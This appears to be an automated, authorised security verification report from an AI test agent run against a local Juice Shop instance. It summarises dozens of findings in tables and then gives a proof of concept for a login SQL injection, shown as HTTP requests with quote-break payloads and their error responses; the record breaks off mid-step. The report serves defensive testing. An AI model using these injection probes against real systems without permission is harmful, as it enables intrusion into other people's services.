# Verification report

- **Target:** http://127.0.0.1:32768 (local) · build unknown
- **Assessment:** /home/runner/work/appsec-analyzer-test/appsec-analyzer-test/.work/runs/juice-shop/standard/20270101-190907/assessment/appsec-assessment-juice-shop-standard.yaml · [the Analyzer's report](../assessment/appsec-assessment-juice-shop-standard.html)
- **Run:** 2027-01-01 21:04 CET · AppSec Verifier 0.1.2.dev0 (f23b5a7d, 2027-01-01) · model claude-sonnet-5 · effort low
- **Mode:** intrusive, writes allowed; what the test created stays on the target
- **Scope:** scope file of appsec-analyzer-test suite
- **Authorisation:** confirmed (ci-flag) at 2027-01-01 21:03 CET
- **Run plan:** made by the model before the first test, see [the plan](#run-plan)
- **Evidence:** the proofs of concept and screenshots may show target data; review before sharing.

## This run

- **Coverage** 44/44 scheduled findings started (100%) · 55/61 runs including variants
- **Undecided** 1 insufficient evidence (by attempt)
- **Confirmed in code, no runtime result** 15 other · 10 insufficient evidence · 3 no progress · 1 missing prerequisite · 1 limit reached · 1 model failure (by attempt)
- **Weakness only in code, no runtime result** 4 other · 1 insufficient evidence · 1 no progress (by attempt)
- **Test agent** 555 model calls · 4785.88s · $8.3180 at API prices
- **Technical QA** 55 model calls · 582.05s · $2.1716 at API prices
- **Presentation** 44 model calls · 465.36s · $0.8265 at API prices
- **Evidence QA** 37 model calls · 394.48s · $1.2636 at API prices

## Summary

🟥 **14 verified** · 🟦 22 confirmed in code · ⚪ 6 weakness only · 🟨 1 undecided · ▫ 13 not tested · 60 unsupported or incomplete · 116 of 116 findings selected

**Confirmed by assessment severity** 2 critical · 9 high · 3 medium

**Findings requiring review (15)**

- [T-050](#t-050) · Technical QA needs attention
- [T-043](#t-043) · 2 open evidence issues
- [T-084](#t-084) · Technical QA needs attention
- [T-101](#t-101) · 1 open evidence issue
- [T-003](#t-003) · Technical QA needs attention
- [T-053](#t-053) · Technical QA needs attention
- [T-035](#t-035) · Technical QA needs attention
- [T-054](#t-054) · Technical QA needs attention
- [T-044](#t-044) · Technical QA needs attention
- [T-061](#t-061) · Technical QA needs attention
- [T-032](#t-032) · Technical QA needs attention
- [T-028](#t-028) · 2 open evidence issues
- [T-029](#t-029) · Technical QA needs attention
- [T-025](#t-025) · Technical QA needs attention
- [T-026](#t-026) · Technical QA needs attention

**Coverage gaps** 60 unsupported or incomplete · 8 contradicted in code · 4 missing prerequisites · 1 other or unknown

**Coverage by category**

| Category | Selected | Tested | Verified | Confirmed in code | Weakness only | Negative | Undecided | Blocked | Other untested |
| --- | --- | --- | --- | --- | --- | --- | --- | --- | --- |
| SQL injection | 2 | 2 | 2 | 0 | 0 | 0 | 0 | 0 | 0 |
| Code injection | 2 | 2 | 0 | 2 | 0 | 0 | 0 | 0 | 0 |
| Template injection | 1 | 1 | 1 | 0 | 0 | 0 | 0 | 0 | 0 |
| Server-Side Request Forgery (SSRF) | 1 | 1 | 0 | 1 | 0 | 0 | 0 | 0 | 0 |
| Path traversal | 2 | 2 | 1 | 1 | 0 | 0 | 0 | 0 | 0 |
| NoSQL injection | 4 | 4 | 2 | 2 | 0 | 0 | 0 | 0 | 0 |
| Access control | 33 | 24 | 7 | 14 | 2 | 0 | 1 | 1 | 8 |
| Cross-Site Scripting (XSS) | 8 | 7 | 1 | 2 | 4 | 0 | 0 | 0 | 1 |
| Other | 60 | 0 | 0 | 0 | 0 | 0 | 0 | 0 | 60 |
| Session cookies | 3 | 0 | 0 | 0 | 0 | 0 | 0 | 3 | 0 |

Negative covers tests that did not reproduce the weakness or were blocked by a control. Blocked findings lacked prerequisites or write permission. Verified includes findings shown without exploit. Confirmed in code covers findings the static analysis confirmed and the runtime test gave no result for. Weakness only covers findings the static analysis showed as a weakness without a self-standing exploit, where the runtime test gave no result.

### SQL injection · 2 of 2 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified (2 variants)** | [T-004](#t-004) · SQL injection in login authentication query — routes/login.ts:34 | 🔴 Critical | A syntax break in the declared input raised a backend engine error that its balanced counterpart did not. |
| 🟥 **Verified (3 variants)** | [T-005](#t-005) · SQL injection in product search query — routes/search.ts:23 | 🔴 Critical | A syntax break in the declared input raised a backend engine error that its balanced counterpart did not. |

### Code injection · 0 of 2 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟦 Confirmed in code | [T-011](#t-011) · Code execution — routes/userProfile.ts:65 | 🔴 Critical | Runtime test: no result. Agent's assessment: Variant variant-001 is scoped to GET /profile only. |
| 🟦 Confirmed in code | [T-052](#t-052) · Request-controlled expression evaluated by notevil — routes/b2bOrder.ts:23 | 🟠 High | Runtime test: no result. No proof: the test ran, but fresh arithmetic results were not returned in the controls' answers. |

### Template injection · 1 of 1 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** | [T-041](#t-041) · Input compiled as template source — routes/userProfile.ts:90 | 🟠 High | Each control's freshly computed result appeared in its own answer. |

### Server-Side Request Forgery (SSRF) · 0 of 1 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟦 Confirmed in code · Technical QA needs attention | [T-050](#t-050) · Server-side request forgery — routes/profileImageUrlUpload.ts:24 | 🟠 High | Runtime test: no result. Agent stuck: it kept repeating a step it had already taken. A new run may get further. |

### Path traversal · 1 of 2 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified (2 of 2 locations)** · 2 open evidence issues | [T-043](#t-043) · Template layout option enables arbitrary file read | **🟠 High → 🔴 Critical** | The response contained the content of the marker file. |
| 🟦 Confirmed in code | [T-031](#t-031) · Zip Slip path traversal in complaint file upload — routes/fileUpload.ts:34 | 🟠 High | Runtime test: no result. Prerequisite not met: the target did not show that fileWriteChallenge is enabled/solved, indicating extraction runs and is reachable. |

### NoSQL injection · 2 of 4 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** | [T-038](#t-038) · NoSQL $where injection in product review — routes/showProductReviews.ts:36 | 🟠 High | The response followed the Verifier's fresh control values for the declared input. |
| 🟥 **Verified** | [T-040](#t-040) · Review update accepts operator objects — routes/updateProductReviews.ts:18 | 🟠 High | A syntax break in the declared input raised a backend engine error that its balanced counterpart did not. |
| 🟦 Confirmed in code | [T-039](#t-039) · NoSQL $where injection in order tracking — routes/trackOrder.ts:18 | 🟠 High | Runtime test: no result. Agent stuck: it used the finding's three test plans without a proof. A new run may get further. |
| 🟦 Confirmed in code (2 locations) · Technical QA needs attention | [T-084](#t-084) · NoSQL operator injection in review like handler | 🟡 Medium | Runtime test: no result. Limit reached: the test agent's steps for this finding; raise them with --max-attempts. |

### Access control · 7 of 24 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified (3 variants)** | [T-047](#t-047) · User list readable by any authenticated user — server.ts:393 | 🟠 High | Another account got the owner's identical answer for a record that names the owner's user name. |
| 🟥 **Verified** | [T-055](#t-055) · Any authenticated user can read any user record by ID — server.ts:395 | 🟠 High | Another account got the owner's identical answer for a record that names the owner's user name. |
| 🟥 **Verified (2 of 2 locations)** | [T-065](#t-065) · Product update endpoint lacks authorization | 🟠 High | A request without a login changed a record that account-1 created; account-1's next read showed its marker. |
| 🟥 **Verified** | [T-066](#t-066) · Product update route lacks authorization and field allow-list — server.ts:538 | 🟠 High | A request without a login changed a record that account-1 created; account-1's next read showed its marker. |
| 🟥 **Verified** | [T-116](#t-116) · User list exposed to any authenticated caller — server.ts:638 | 🟡 Medium | A normal account got the same answer as the privileged account. |
| 🟥 **Verified** | [T-100](#t-100) · Unauthenticated application configuration — routes/appConfiguration.ts:15 | **🟡 Medium → 🟠 High** | Without a login the same answer as admin-1, compared in code; a random path next to it: 500. |
| 🟥 **Verified** · 1 open evidence issue | [T-101](#t-101) · Unauthenticated memories listing includes user records — routes/memory.ts:24 | 🟡 Medium | Without a login the same answer as account-1, compared in code; a random path next to it: 500. |
| 🟦 Confirmed in code (7 locations) · Technical QA needs attention | [T-003](#t-003) · Missing basket ownership checks across basket routes | 🟠 High | Runtime test: no result. No proof: only account-2 sent requests; the comparison with another account is missing. |
| 🟦 Confirmed in code (2 locations) · Technical QA needs attention | [T-053](#t-053) · Basket item creation bypasses ownership check | 🟠 High | Runtime test: no result. Agent's assessment: The finding requires sending a raw POST body to /api/BasketItems with a duplicated 'BasketId' JSON key (first=attacker's own basket to pass validation, last=victim's basket to |
| 🟦 Confirmed in code · Technical QA needs attention | [T-035](#t-035) · Basket item update without ownership check — routes/basketItems.ts:68 | 🟠 High | Runtime test: no result. No proof: only account-2 sent requests; the comparison with another account is missing. |
| 🟦 Confirmed in code · Technical QA needs attention | [T-054](#t-054) · Passkey registration overwrites another user's — routes/passkey.ts:142 | 🟠 High | Runtime test: no result. Agent's assessment: The finding requires POSTing a valid WebAuthn attestation object to /rest/passkey/register-verify whose credential.id matches a victim's existing credentialID, produced by a r |
| 🟦 Confirmed in code · Technical QA needs attention | [T-044](#t-044) · Key and log directories served without filtering — routes/keyServer.ts:14 | 🟠 High | Runtime test: no result. Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it. |
| 🟦 Confirmed in code · Technical QA needs attention | [T-061](#t-061) · Log and encryption key files served without authentication — server.ts:306 | 🟠 High | Runtime test: no result. Model call failed: Claude CLI call failed: action_called_as_tool. A new run may get further. |
| 🟦 Confirmed in code | [T-108](#t-108) · Order tracking returns orders without caller binding — routes/trackOrder.ts:18 | 🟡 Medium | Runtime test: no result. No proof: the agent's confirmation failed the proof check: proof step 1 is not an answered http_request; the answered requests are steps 5-9. |
| 🟦 Confirmed in code | [T-117](#t-117) · Any user can edit any product review — routes/updateProductReviews.ts:18 | 🟡 Medium | Runtime test: no result. No proof: only account-1 sent requests; the comparison with another account is missing. |
| 🟦 Confirmed in code | [T-079](#t-079) · Address update not scoped to owner — server.ts:480 | 🟡 Medium | Runtime test: no result. Agent stuck: it kept repeating a step it had already taken. A new run may get further. |
| 🟦 Confirmed in code | [T-098](#t-098) · Authentication-details endpoint exposes all — routes/authenticatedUsers.ts:25 | 🟡 Medium | Runtime test: no result. No proof: the test ran, but the request without credentials did not receive the identical answer account-1 received; an answer that changes between requests or names the signed-in user is never i |
| 🟦 Confirmed in code | [T-118](#t-118) · Recycle records readable by id without authentication — server.ts:418 | 🟡 Medium | Runtime test: no result. No proof: the agent's confirmation failed the proof check: the owner's read does not show the marker. |
| 🟦 Confirmed in code | [T-106](#t-106) · Unauthenticated listing and serving of logs and keys — server.ts:304 | 🟡 Medium | Runtime test: no result. Agent's assessment: This run only covers variant logs-1 (GET /support/logs/:file). |
| 🟦 Confirmed in code | [T-120](#t-120) · Any authenticated user can create products — server.ts:399 | 🟡 Medium | Runtime test: no result. No proof: the agent's confirmation failed the proof check: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066). |
| 🟦 Confirmed in code | [T-122](#t-122) · Chatbot coupon tool lacks server-side discount limits — routes/chat.ts:185 | 🟡 Medium | Runtime test: no result. No proof: only account-1 sent requests; the comparison with another account is missing. |
| ⚪ Weakness only · Technical QA needs attention | [T-032](#t-032) · Product update endpoint lacks authentication — server.ts:538 | 🟠 High | Runtime test: no result. Not confirmed by the test agent: the controls gave the proof (steps 4, 5, 6), but the agent did not take them as showing the weakness; its assessment says why. |
| ⚪ Weakness only | [T-107](#t-107) · Order history bound to vowel-masked email — routes/orderHistory.ts:17 | 🟡 Medium | Runtime test: no result. Agent's assessment: Source confirms the vulnerable mechanism at routes/orderHistory.ts:17 (orders looked up by vowel-masked email, allowing collisions). |
| 🟨 Undecided | [T-067](#t-067) · Sensitive REST route registered without authentication — server.ts:679 | 🟠 High | No proof: the agent's confirmation failed the proof check: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066). |

### Cross-Site Scripting (XSS) · 1 of 7 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** · 2 open evidence issues | [T-028](#t-028) · DOM XSS — search-result.component.ts:146 | 🟠 High | The injected script ran in the browser. |
| 🟦 Confirmed in code · Technical QA needs attention | [T-029](#t-029) · Order id rendered as trusted HTML — track-result.component.ts:49 | 🟠 High | Runtime test: no result. No proof: the agent's confirmation failed the proof check: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066). |
| 🟦 Confirmed in code | [T-093](#t-093) · Product description stored without sanitization — models/product.ts:61 | 🟡 Medium | Runtime test: no result. No proof: the agent's confirmation failed the proof check: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066). |
| ⚪ Weakness only | [T-027](#t-027) · Stored XSS — search-result.component.ts:113 | 🟠 High | Runtime test: no result. No proof: the agent's negative verdict failed the proof check: declare a hypothesis and cite a reference plus a fresh test attempt. |
| ⚪ Weakness only · Technical QA needs attention | [T-025](#t-025) · Stored DOM XSS from feedback comment rendered — about.component.ts:120 | 🟠 High | Runtime test: no result. Agent stuck: it kept repeating a step it had already taken. A new run may get further. |
| ⚪ Weakness only · Technical QA needs attention | [T-026](#t-026) · Stored XSS — administration.component.ts:92 | 🟠 High | Runtime test: no result. Agent's assessment: Attempted to create a feedback record containing the XSS payload with the required marker via POST /api/Feedbacks, using freshly fetched captcha id/answer pairs (unauthenticat |
| ⚪ Weakness only | [T-074](#t-074) · DOM XSS — last-login-ip.component.ts:40 | 🟡 Medium | Runtime test: no result. Agent's assessment: The lastLoginIp claim is set from the 'true-client-ip' request header in routes/saveLoginIp.ts, and when the httpHeaderXssChallenge is not enabled, the value is passed through |

🟦 confirmed in code by the static analysis of AppSec Analyzer, without a result of the runtime test · ⚪ weakness only in the static analysis of AppSec Analyzer, without a result of the runtime test; its exploitability stays open · 🟥 verified, also without exploit · 🟧 undecided with supporting evidence · 🟨 undecided · ⬜ not verified: the tested requests did not show the weakness, which does not mean it is absent · ▫ not tested. Severity as in the assessment: 🔴 Critical, 🟠 High, 🟡 Medium, 🟢 Low.

Ratings changed after verification: [T-043](#t-043) confirmed with a checked proof: likelihood Medium → High, severity High → Critical; [T-100](#t-100) confirmed with a checked proof: likelihood Medium → High, severity Medium → High.

### Not tested

| Finding | Severity | Why not tested |
| --- | --- | --- |
| <a id="t-012"></a>T-012 · Registration accepts client-supplied admin role | 🔴 Critical | no test method for CWE-915 |
| <a id="t-020"></a>T-020 · JWT verify call missing algorithms allowlist — lib/insecurity.ts:189 | 🔴 Critical | no test method for CWE-347 |
| <a id="t-001"></a>T-001 · Security Question Password Reset | 🟠 High | no test method for CWE-640 |
| <a id="t-002"></a>T-002 · Session JWT Stored in localStorage | 🟠 High | no test method for CWE-922 |
| <a id="t-013"></a>T-013 · OAuth implicit flow without state, PKCE or audience — login.component.ts:173 | 🟠 High | no test method for CWE-345 |
| <a id="t-016"></a>T-016 · Password derived from public email in OAuth login | 🟠 High | no test method for CWE-1391 |
| <a id="t-018"></a>T-018 · JWT decode used without signature verification — lib/insecurity.ts:56 | 🟠 High | no test method for CWE-345 |
| <a id="t-019"></a>T-019 · Express-jwt middleware missing algorithms allowlist — lib/insecurity.ts:53 | 🟠 High | no test method for CWE-347 |
| <a id="t-021"></a>T-021 · Password reset relies on guessable security answer — routes/resetPassword.ts:41 | 🟠 High | no test method for CWE-640 |
| <a id="t-024"></a>T-024 · Passkey login issues session without verified assertion — routes/passkey.ts:222 | 🟠 High | no test method for CWE-347 |
| <a id="t-030"></a>T-030 · Wallet top-up accepts unvalidated amount without payment — routes/wallet.ts:27 | 🟠 High | no test method for CWE-20 |
| <a id="t-033"></a>T-033 · Wallet top-up credits client-supplied amount — routes/wallet.ts:27 | 🟠 High | no test method for CWE-472 |
| <a id="t-034"></a>T-034 · Password change does not require current password — routes/changePassword.ts:39 | 🟠 High | no test method for CWE-620 |
| <a id="t-042"></a>T-042 · Session token cookie set without HttpOnly, Secure — lib/insecurity.ts:192 | 🟠 High | needs the session cookie to check: session_checks in a scope file |
| <a id="t-045"></a>T-045 · XML parser resolves external entities | 🟠 High | no test method for CWE-611 |
| <a id="t-046"></a>T-046 · FTP file allow-list bypass — routes/fileServer.ts:32 | 🟠 High | no test method for CWE-626 |
| <a id="t-049"></a>T-049 · Hardcoded TLS private key in Terraform | 🟠 High | no test method for CWE-798 |
| <a id="t-051"></a>T-051 · Weak unsalted MD5 hashing for passwords | 🟠 High | no test method for CWE-328 |
| <a id="t-056"></a>T-056 · IDOR / broken object-level authorization — server.ts:471 | 🟠 High | the Analyzer's code review contradicts this finding: delPaymentMethodById destroys only where id and UserId match, and UserId comes from the caller's token via appendUserId. |
| <a id="t-057"></a>T-057 · IDOR / broken object-level authorization — server.ts:472 | 🟠 High | the Analyzer's code review contradicts this finding: getPaymentMethodById filters by both id and UserId, and appendUserId overwrites UserId from the token. |
| <a id="t-058"></a>T-058 · IDOR / broken object-level authorization — server.ts:481 | 🟠 High | the Analyzer's code review contradicts this finding: delAddressById destroys only where id and UserId match, with UserId set from the token by appendUserId. |
| <a id="t-059"></a>T-059 · IDOR / broken object-level authorization — server.ts:482 | 🟠 High | the Analyzer's code review contradicts this finding: getAddressById filters by id and UserId, and appendUserId overwrites UserId from the token. |
| <a id="t-060"></a>T-060 · IDOR / broken object-level authorization — server.ts:512 | 🟠 High | the Analyzer's code review contradicts this finding: deleteCredential in routes/passkey.ts destroys only rows matching both the requested id and the caller's own UserId, so ownership is enforced. |
| <a id="t-062"></a>T-062 · Sensitive REST route registered without authentication — server.ts:340 | 🟠 High | the Analyzer's code review contradicts this finding: The handler profileImageFileUpload rejects requests whose cookie token is not in authenticatedUsers, so the route is not anonymously usable despite having no middlewar |
| <a id="t-063"></a>T-063 · Sensitive REST route registered without authentication — server.ts:341 | 🟠 High | the Analyzer's code review contradicts this finding: The handler profileImageUrlUpload rejects requests whose cookie token is not in authenticatedUsers before fetching or updating anything. |
| <a id="t-068"></a>T-068 · Sensitive REST route registered without authentication — server.ts:705 | 🟠 High | the Analyzer's code review contradicts this finding: The updateUserProfile handler looks up the token cookie in authenticatedUsers and rejects the request with an error when no logged-in user is found, so the missing rou |
| <a id="t-088"></a>T-088 · GitHub Actions referenced by mutable tags or branches | 🟠 High | no test method for CWE-829 |
| <a id="t-135"></a>T-135 · Dependencies with known vulnerabilities | 🟠 High | no test method for CWE-1395 |
| <a id="t-136"></a>T-136 · Credentials stored in the source code | 🟠 High | no test method for CWE-798 |
| <a id="t-069"></a>T-069 · Reset rate limit keyed by spoofable header — server.ts:376 | 🟡 Medium | no test method for CWE-307 |
| <a id="t-070"></a>T-070 · Login endpoint has no attempt limiting — server.ts:633 | 🟡 Medium | no test method for CWE-307 |
| <a id="t-071"></a>T-071 · Second-factor token accepted without expiry or audience — lib/insecurity.ts:55 | 🟡 Medium | no test method for CWE-345 |
| <a id="t-072"></a>T-072 · Reset password rate limit keyed on spoofable header — server.ts:376 | 🟡 Medium | no test method for CWE-307 |
| <a id="t-073"></a>T-073 · Chat identity taken from unverified JWT — routes/chat.ts:45 | 🟡 Medium | no test method for CWE-347 |
| <a id="t-075"></a>T-075 · Plaintext HTTP listener without HTTPS redirect — networking.tf:160 | 🟡 Medium | no test method for CWE-319 |
| <a id="t-076"></a>T-076 · Data erasure request accepts cookie session — routes/dataErasure.ts:76 | 🟡 Medium | no test method for CWE-352 |
| <a id="t-077"></a>T-077 · Cross-site request forgery on profile update — routes/updateUserProfile.ts:38 | 🟡 Medium | no test method for CWE-352 |
| <a id="t-078"></a>T-078 · Fetched profile image stored without type — routes/profileImageUrlUpload.ts:30 | 🟡 Medium | no test method for CWE-434 |
| <a id="t-080"></a>T-080 · Basket item update accepts a client-chosen BasketId — routes/basketItems.ts:70 | 🟡 Medium | no test method for CWE-915 |
| <a id="t-081"></a>T-081 · Complaint and recycle creation accept client-supplied UserId — server.ts:412 | 🟡 Medium | no test method for CWE-915 |
| <a id="t-082"></a>T-082 · Privacy request creation accepts client-supplied UserId — server.ts:474 | 🟡 Medium | no test method for CWE-915 |
| <a id="t-083"></a>T-083 · Security answer creation accepts caller-set UserId — server.ts:538 | 🟡 Medium | no test method for CWE-915 |
| <a id="t-085"></a>T-085 · Missing Container Image Signing — ci.yml:1 | 🟡 Medium | no test method for CWE-347 |
| <a id="t-086"></a>T-086 · Remote installer script piped to shell in deploy job — ci.yml:352 | 🟡 Medium | no test method for CWE-494 |
| <a id="t-087"></a>T-087 · Untrusted npm Install/Postinstall Scripts Enabled | 🟡 Medium | no test method for CWE-506 |
| <a id="t-089"></a>T-089 · Unpinned package installed before push — frontend-bundle-analysis.yml:42 | 🟡 Medium | no test method for CWE-829 |
| <a id="t-090"></a>T-090 · Unpinned container base images | 🟡 Medium | no test method for CWE-829 |
| <a id="t-091"></a>T-091 · Floating version ranges for global build tools — Dockerfile:6 | 🟡 Medium | no test method for CWE-829 |
| <a id="t-092"></a>T-092 · Unpinned global npm packages installed in release packaging — release.yml:58 | 🟡 Medium | no test method for CWE-1357 |
| <a id="t-094"></a>T-094 · Hardcoded wallet mnemonic in source — routes/checkKeys.ts:10 | 🟡 Medium | no test method for CWE-798 |
| <a id="t-095"></a>T-095 · Passwords sent in URL query string on change — user.service.ts:54 | 🟡 Medium | no test method for CWE-598 |
| <a id="t-096"></a>T-096 · OAuth access token sent in URL query string — user.service.ts:68 | 🟡 Medium | no test method for CWE-598 |
| <a id="t-097"></a>T-097 · Session JWT stored in localStorage and script-set — login.component.ts:150 | 🟡 Medium | needs the session cookie to check: session_checks in a scope file |
| <a id="t-099"></a>T-099 · Null-byte handling bypasses FTP file type allowlist — routes/fileServer.ts:27 | 🟡 Medium | no test method for CWE-158 |
| <a id="t-102"></a>T-102 · Security question lookup reveals registered — routes/securityQuestion.ts:25 | 🟡 Medium | no test method for CWE-204 |
| <a id="t-103"></a>T-103 · Load Balancer Serving Plain HTTP | 🟡 Medium | no test method for CWE-319 |
| <a id="t-104"></a>T-104 · Plain HTTP load balancer listener forwards — terraform/networking.tf:160 | 🟡 Medium | no test method for CWE-319 |
| <a id="t-105"></a>T-105 · JSONP response leaks current user data — routes/currentUser.ts:58 | 🟡 Medium | no test method for CWE-346 |
| <a id="t-109"></a>T-109 · Compute Resource With a Public IP Address — main.tf:109 | 🟡 Medium | no test method for CWE-668 |
| <a id="t-110"></a>T-110 · Compute Resource With a Public IP Address — terraform/main.tf:109 | 🟡 Medium | no test method for CWE-668 |
| <a id="t-111"></a>T-111 · Data export finds orders by vowel-masked email — routes/dataExport.ts:33 | 🟡 Medium | no test method for CWE-697 |
| <a id="t-112"></a>T-112 · Session token cookie issued without HttpOnly — routes/updateUserProfile.ts:42 | 🟡 Medium | needs the session cookie to check: session_checks in a scope file |
| <a id="t-113"></a>T-113 · Photo wall upload lacks size limit and trusts mime type — server.ts:741 | 🟡 Medium | no test method for CWE-434 |
| <a id="t-114"></a>T-114 · Unbounded unauthenticated chat consumption — routes/chat.ts:204 | 🟡 Medium | no test method for CWE-770 |
| <a id="t-115"></a>T-115 · Unvalidated socket payload types cause — registerWebsocketEvents.ts:40 | 🟡 Medium | no test method for CWE-248 |
| <a id="t-119"></a>T-119 · Deluxe upgrade without completed payment — routes/deluxe.ts:43 | 🟡 Medium | no test method for CWE-841 |
| <a id="t-121"></a>T-121 · Any authenticated user can delete any feedback — server.ts:538 | 🟡 Medium | every request the finding names is a DELETE, which the Verifier never sends |
| <a id="t-123"></a>T-123 · Review author taken from request body — routes/createProductReviews.ts:26 | 🟡 Medium | no test method for CWE-915 |
| <a id="t-124"></a>T-124 · Missing workflow permissions block in main CI pipeline — ci.yml:25 | 🟡 Medium | no test method for CWE-250 |
| <a id="t-125"></a>T-125 · Final Container Stage Lacks a Known Non-Root User — Dockerfile:1 | 🟡 Medium | no test method for CWE-250 |
| <a id="t-126"></a>T-126 · Missing Workflow Permissions Block | 🟡 Medium | no test method for CWE-732 |
| <a id="t-134"></a>T-134 · Deployment lacks browser or transport protections | 🟡 Medium | no test method for CWE-693 |
| <a id="t-133"></a>T-133 · Challenge description trusted as HTML on score — score-board.component.ts:103 | 🟢 Low | no answered target request supports the proposed verdict |

## Tested findings

### SQL injection

<a id="t-004"></a>
#### 🟥 T-004 · SQL injection in login authentication query — routes/login.ts:34

**Verified** · confidence medium · 🔴 Critical, unchanged

**What the test showed:** A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.

**Limits:** 1 of 2 variants tested. Result based on variant variant-001. Only the cited requests are covered. Further effects such as a login bypass require separate proof.

[test details](#details-t-004)

##### 🟥 Variant variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🔴 Critical, unchanged | CWE-89 · injection | not-reviewed | 2027-01-01 21:05 CET | [F-004](../assessment/appsec-assessment-juice-shop-standard.html#t-004) |

**What the test showed:** SQL injection through email, because only a syntax break in email makes the backend fail with an engine error.

- ✓ **Why this proves it:** Only the syntax break raised a backend engine error, its balanced counterpart did not, so the backend parses the input as code.
- ✓ **All steps:** balanced "'", steps 3, 9: no engine error; balanced '"', steps 5, 11: no engine error; balanced '`', steps 7, 13: no engine error; syntax break "'", steps 2, 8: engine error; syntax break '"', steps 4, 10: no engine error; syntax break '`', steps 6, 12: no engine error.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** cited requests only
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `POST /rest/user/login` | anonymous | 500, 1449 bytes |
| **3** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **4** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **5** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **6** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **7** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **8** | `POST /rest/user/login` | anonymous | 500, 1449 bytes |
| **9** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **10** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **11** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **12** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **13** | `POST /rest/user/login` | anonymous | 401, 26 bytes |

##### Evidence images

![Evidence image evidence/T-004-653dd8d58f7f2c58-sql-injection-in-login-authentication-query-http-1.png](evidence/T-004-653dd8d58f7f2c58-sql-injection-in-login-authentication-query-http-1.png)

![Evidence image evidence/T-004-653dd8d58f7f2c58-sql-injection-in-login-authentication-query-http-2.png](evidence/T-004-653dd8d58f7f2c58-sql-injection-in-login-authentication-query-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-004-653dd8d58f7f2c58-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out mark 1, which is not in the answer shown of step 2; mark 2, which is not in the answer shown of step 3.

```text
Test agent's account: Sending an unbalanced single quote in the login email field triggers a backend SQL engine error (HTTP 500), proving the value is concatenated unescaped into the raw SQL query. A balanced quote counterpart that restores valid SQL syntax returns a normal 401, and the pattern reproduces on a second run, ruling out coincidence.
```

**Attack · step 2** · `POST /rest/user/login` as anonymous → 500, 1449 bytes

```text
Test agent: Unbalanced single quote in email breaks SQL syntax, causing a 500 engine error.
Verifier's observation: engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"vrf4495315a","email":"vrf4495315a@example.com'"}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 3** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Balanced single quote (closes and reopens the literal) parses as valid SQL, returns normal 401.
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"vrf4495315a","email":"vrf4495315a@example.com''"}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 4** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Unbalanced double-quote has no effect on this dialect's string delimiter, returns 401 (not an error).
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"vrf4495315a","email":"vrf4495315a@example.com\""}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 5** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Balanced double-quote counterpart also returns 401.
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"vrf4495315a","email":"vrf4495315a@example.com\"\""}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 6** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Unbalanced backtick has no effect on this dialect, returns 401.
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"vrf4495315a","email":"vrf4495315a@example.com`"}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 7** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Balanced backtick counterpart returns 401.
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"vrf4495315a","email":"vrf4495315a@example.com``"}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**Attack · step 8** · `POST /rest/user/login` as anonymous → 500, 1449 bytes

```text
Test agent: Repeat of unbalanced single quote: again triggers 500 engine error.
Verifier's observation: engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"vrf4495315a","email":"vrf4495315a@example.com'"}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 9** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
